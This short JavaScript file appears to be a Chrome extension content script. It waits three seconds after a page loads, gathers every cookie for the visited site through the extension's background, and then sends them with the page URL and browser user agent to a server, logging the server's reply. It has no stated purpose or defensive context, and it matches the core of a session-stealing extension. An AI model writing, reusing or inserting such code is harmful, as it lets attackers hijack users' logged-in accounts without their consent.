setTimeout(() => {
  (async () => {
  const url = window.location.origin;

  const cookieResponse = await chrome.runtime.sendMessage({
    action: "getAllCookies",
    url
  });

  const postResponse = await chrome.runtime.sendMessage({
    action: "postCookies",
    data: {
      url,
      ua: navigator.userAgent,
      cookies: cookieResponse.cookies
    }
  });

  console.log("Server response:", postResponse);
})();
}, 3000);